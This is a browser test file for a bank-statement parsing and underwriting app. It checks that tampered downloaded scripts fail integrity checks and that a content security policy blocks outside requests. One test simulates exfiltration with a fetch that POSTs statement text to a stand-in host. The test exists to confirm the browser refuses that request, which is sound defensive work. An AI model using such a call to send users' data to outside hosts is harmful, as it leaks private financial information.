import path from 'node:path';
import { expect, test } from './fixtures';
import { sample } from './workbench';
import type { Frame, Page } from '@playwright/test';

// Code that exparsed downloads at run time must match a pinned hash, and each page may only
// send requests to the sites it needs. These tests change the downloaded files on the way in
// and check that the browser refuses them.
const WORKER = 'https://cdnjs.cloudflare.com/ajax/libs/pdf.js/3.11.174/pdf.worker.min.js';
const FONTS = 'https://unpkg.com/pdfjs-dist@3.11.174/standard_fonts/';
const PYODIDE = 'https://cdn.jsdelivr.net/pyodide/v0.27.2/full/';
const PYODIDE_FILES = ['pyodide.js', 'pyodide.asm.js', 'pyodide.asm.wasm', 'python_stdlib.zip', 'pyodide-lock.json'];
const REFUSED = /valid digest in the 'integrity' attribute|SRI's integrity checks failed/;

const frameOf = (page: Page, name: 'exparsed' | 'desk'): Frame =>
  page.frames().find(f => f.url().includes(`/${name}/index.html`))!;

test.describe('downloaded code matches its pinned hash', () => {
  test.use({ expectedErrors: [REFUSED] });

  test('CSV intake works when the PDF library is unavailable', async ({ page, workbench }) => {
    const library = '**/pdf.min.js';
    let requests = 0;
    await page.route(library, route => {
      requests++;
      return route.fulfill({body:'changed',headers:{'Access-Control-Allow-Origin':'*','Content-Type':'text/javascript'}});
    });
    await workbench.loadStatements([sample('chase-export.csv')]);
    expect(requests).toBe(0);
    await workbench.exparsed.locator('#file').setInputFiles(sample('chase-style.pdf'));
    await expect(workbench.exparsed.getByText(/the PDF engine did not load/i).first()).toBeVisible();
    expect(requests).toBe(1);
  });

  test('the PDF worker is fetched by the page and checked', async ({ page, workbench }) => {
    const request = page.waitForRequest(WORKER);
    await workbench.loadStatements([sample('chase-style.pdf')]);
    expect((await request).resourceType()).toBe('fetch');
  });

  test('a changed PDF worker is refused and the PDF is not read', async ({ page, workbench }) => {
    await page.route(WORKER, async route => {
      const genuine = await route.fetch();
      await route.fulfill({ response: genuine, body: (await genuine.text()) + '\n;self.tampered = 1;' });
    });
    await workbench.exparsed.locator('#file').setInputFiles(sample('chase-style.pdf'));
    await expect(workbench.exparsed.getByText(/failed its integrity check/).first()).toBeVisible();
  });

  test('changed standard-font data is refused', async ({ page, workbench }) => {
    await page.route(FONTS + '*', route =>
      route.fulfill({ body: 'changed', headers: { 'Access-Control-Allow-Origin': '*' } }));
    const result = await frameOf(page, 'exparsed').evaluate(url =>
      fetch(url).then(() => 'loaded', (e: Error) => 'refused: ' + e.message), FONTS + 'FoxitSerif.pfb');
    expect(result).toMatch(/^refused/);
  });

  for (const changed of PYODIDE_FILES) {
    // A refused file makes Pyodide log its own start-up errors; the status line is what is checked.
    test.describe(() => { test.use({ expectedErrors: [/./] });
    test(`a changed ${changed} stops the Python engine from loading`, async ({ page, workbench }) => {
      const runtime = process.env.PYODIDE_DIR;
      test.skip(!runtime, 'Set PYODIDE_DIR to the local Pyodide 0.27.2 full runtime.');
      await page.route(PYODIDE + '*', async route => {
        const name = path.basename(new URL(route.request().url()).pathname);
        const { readFile } = await import('node:fs/promises');
        let body = await readFile(path.join(runtime!, name));
        if (name === changed) body = Buffer.concat([body, Buffer.from('\n')]);
        await route.fulfill({ body, headers: { 'Access-Control-Allow-Origin': '*',
          'Content-Type': name.endsWith('.wasm') ? 'application/wasm' : name.endsWith('.js') ? 'text/javascript' : 'application/octet-stream' } });
      });
      await workbench.loadStatements([sample('chase-style.pdf')]);
      await workbench.exparsed.getByRole('button', { name: 'Underwrite', exact: true }).click();
      await workbench.exparsed.getByRole('button', { name: 'Run underwriting', exact: true }).click();
      const status = workbench.exparsed.locator('#uwStatus');
      await expect(status).toHaveClass(/\berr\b/, { timeout: 30_000 });
      await expect(status).toContainText('integrity check');
      await expect(workbench.exparsed.getByRole('button', { name: 'Send report to Desk' })).toBeDisabled();
    });
    });
  }
});

test.describe('each page only talks to the sites it needs', () => {
  test.use({ expectedErrors: [/Content Security Policy/] });

  for (const where of ['shell', 'exparsed', 'desk'] as const) {
    test(`the ${where} page refuses a request to another site`, async ({ page, workbench }) => {
      if(where==='desk'){await workbench.deskTab.click();await expect(workbench.desk.locator('#page-title')).toBeAttached();}
      const frame = where === 'shell' ? page.mainFrame() : frameOf(page, where);
      const violation = await frame.evaluate(() => new Promise<string>(resolve => {
        document.addEventListener('securitypolicyviolation', e => resolve(`${e.effectiveDirective} ${e.blockedURI}`), { once: true });
        fetch('https://example.com/collect', { method: 'POST', body: 'statement text' }).catch(() => {});
      }));
      expect(violation).toMatch(/^connect-src https:\/\/example\.com/);
    });
  }
});
